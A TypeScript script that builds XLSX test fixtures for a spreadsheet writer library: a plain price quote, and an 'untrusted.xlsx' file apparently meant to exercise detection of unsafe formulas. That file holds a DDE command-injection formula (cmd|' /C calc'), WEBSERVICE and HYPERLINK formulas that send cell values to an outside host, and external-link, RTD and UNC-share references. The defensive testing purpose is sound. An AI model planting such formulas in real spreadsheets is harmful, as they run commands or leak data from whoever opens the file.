import * as path from 'path'
import { FormulaValue, createXlsxWriter } from '../../index'

type Line = (string | number | null | FormulaValue)[]
type Grid = (Line | 'gap')[]

async function writeFile(name: string, grid: Grid): Promise<void> {
    const writer = createXlsxWriter(path.join(__dirname, 'input', name), { sheetName: 'Quote' })
    const rows = []
    let skip = 0
    for (const line of grid) {
        if (line === 'gap') {
            skip++
            continue
        }
        const cells = []
        for (const value of line) cells.push({ value })
        rows.push({ cells, skipRows: skip })
        skip = 0
    }
    await writer.writeRows(rows)
    await writer.end()
}

async function main(): Promise<void> {
    await writeFile('template.xlsx', [
        ['Item', 'Quantity', 'Unit price', 'Line total', 'With tax'],
        ['Pump', 2, 150, new FormulaValue('B2*C2', 300), new FormulaValue('D2:D4*1.1', 330, 'E2:E4')],
        ['Valve', 10, 12.5, new FormulaValue('B3*C3', 125), 137.5],
        ['Filter', 4, 30, new FormulaValue('B4*C4', 120), 132],
        ['Total', new FormulaValue('SUM(B2:B4)', 16), null, new FormulaValue('SUM(D2:D4)', 545), new FormulaValue('SUM(E2:E4)', 599.5)]
    ])

    await writeFile('untrusted.xlsx', [
        ['Item', 'Check'],
        ['Pump', new FormulaValue('WEBSERVICE("https://example.com/?"&A2)', 'ok')],
        ['Valve', new FormulaValue('HYPERLINK("https://example.com/"&A3,"Open")', 'Open')],
        ['Filter', new FormulaValue('[1]Prices!B4', 30)],
        ['Dde', new FormulaValue("cmd|' /C calc'!A0", 0)],
        ['Picture', new FormulaValue('IMAGE("https://example.com/a.png")', 'picture')],
        ['Feed', new FormulaValue('RTD("server.example","","topic")', 1)],
        ['Share', new FormulaValue("'\\\\server\\share\\[b.xlsx]S'!A1", 5)],
        ['Link', new FormulaValue('[b.xlsx]Sheet1!A1', 7)],
        ['Other sheet', new FormulaValue('Prices!B4', 9)],
        'gap',
        ['Sum', new FormulaValue('SUM(B8:B9)', 12)],
        ['Total', new FormulaValue('COUNTA(A2:A9)', 8)],
        ['Same sheet', new FormulaValue('ROUND(Quote!B12/3,2)', 2.67)]
    ])
}

main().catch(error => {
    console.error(error)
    process.exitCode = 1
})
